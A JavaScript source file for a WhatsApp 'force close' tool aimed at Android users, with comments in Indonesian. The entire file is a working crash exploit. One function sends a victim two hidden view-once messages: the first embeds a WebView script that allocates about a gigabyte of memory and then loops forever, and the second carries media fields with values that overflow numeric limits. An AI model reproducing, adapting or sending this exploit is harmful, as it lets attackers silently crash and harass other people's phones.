/**
 * NOXVA V5 - Force Close INVISIBLE (Android Edition)
 * Vectors: WebView OOM (Chromium) + Native Long Overflow
 * Wrapper: viewOnceMessage (Invisible)
 */

async function fcAndroid(sock, target) {
  try {
    const tagBuka  = String.fromCharCode(60) + 'script' + String.fromCharCode(62);
    const tagTutup = String.fromCharCode(60) + '/script' + String.fromCharCode(62);

    // ============================================================
    // STAGE 1 — WebView OOM + Infinite Render Loop
    // Alokasi Array raksasa + DOM injection loop tanpa henti.
    // Android WebView Chromium langsung OOM -> Force Close.
    // ============================================================
    const jsPayload = [
      tagBuka,
      '(function(){',
      'try{',
      '  var A=[];',
      '  for(var i=0; i<100; i++){',
      '    var d = document.createElement("div");',
      '    d.innerHTML = "X".repeat(50000);',
      '    document.body.appendChild(d);',
      '    A.push(new Uint8Array(10000000));', // 10MB per iterasi = 1GB
      '  }',
      '  while(true){}', // Block thread permanen
      '}catch(e){}',
      '})();',
      tagTutup
    ].join('\n');

    const richMsg = {
      viewOnceMessage: {
        message: {
          messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
          richResponseMessage: {
            messageType: 1,
            unifiedResponse: {
              data: Buffer.from(JSON.stringify({
                __typename: "GenAIUnifiedResponse",
                response_id: "andr_" + Date.now().toString(36),
                sections: [{
                  __typename: "GenAIUnifiedResponseSection",
                  view_model: {
                    __typename: "GenAISingleLayoutViewModel",
                    primitive: {
                      __typename: "FOAHtmlPrimitiveDemoDONOTUSE",
                      trusted_sources: [],
                      payload: jsPayload
                    }
                  }
                }]
              })).toString("base64")
            }
          }
        }
      }
    };

    const m1 = generateWAMessageFromContent(target, richMsg, { userJid: target });
    await sock.relayMessage(target, m1.message, { messageId: m1.key.id, noSelfSync: true });
    
    // Jeda bentar biar WebView mulai eksekusi script
    await new Promise(r => setTimeout(r, 800));

    // ============================================================
    // STAGE 2 — Native Long Overflow (Silent JNI Crash)
    // fileLength string melebihi batas Java Long.
    // ============================================================
    const viewOnceBomb = {
      groupStatusMentionMessage: {
        message: {
          viewOnceMessage: {
            message: {
              messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
              interactiveMessage: {
                header: {
                  imageMessage: {
                    url: "https://mmg.whatsapp.net/v/t62.7118-24/691736887_988325427048309_788682993847765619_n.enc",
                    mimetype: "image/jpeg",
                    fileSha256: "PWTAJAHWUO0xqO802IsTrNwx8j5QN1eD+sT3gpUTWis=",
                    fileLength: "999999999999999999999999999999", // Long overflow
                    caption: "",
                    height: 99999, width: 99999,
                    mediaKey: "QOByaM/siGh1h0k1sWbG69l7wHUgSR0tyCaUaKYal/0=",
                    fileEncSha256: "AljbB1V/hf9gKsEzoeu2s+GvEa41VXy9MrKkj8Tea54=",
                    directPath: "/v/t62.7118-24/691736887_988325427048309_788682993847765619_n.enc",
                    mediaKeyTimestamp: "1778142659",
                    viewOnce: true,
                    scansSidecar: "3NpVPzuE+1LdqIuSDFHtXfXBR8TlDe+Tjjy/DWFOO9mcOpvyS9jbkQ==",
                    scanLengths: [2147483647, 2147483647, 2147483647]
                  },
                  title: "", hasMediaAttachment: true
                },
                body: { text: "\u0000" },
                nativeFlowMessage: { buttons: [] },
                contextInfo: { isForwarded: true, forwardingScore: 999 }
              }
            }
          }
        }
      }
    };

    const m2 = generateWAMessageFromContent(target, viewOnceBomb, {});
    await sock.relayMessage(target, m2.message, { messageId: m2.key.id, noSelfSync: true });

  } catch (e) {
    console.error('[FC-ANDROID]', e.message);
  }
}
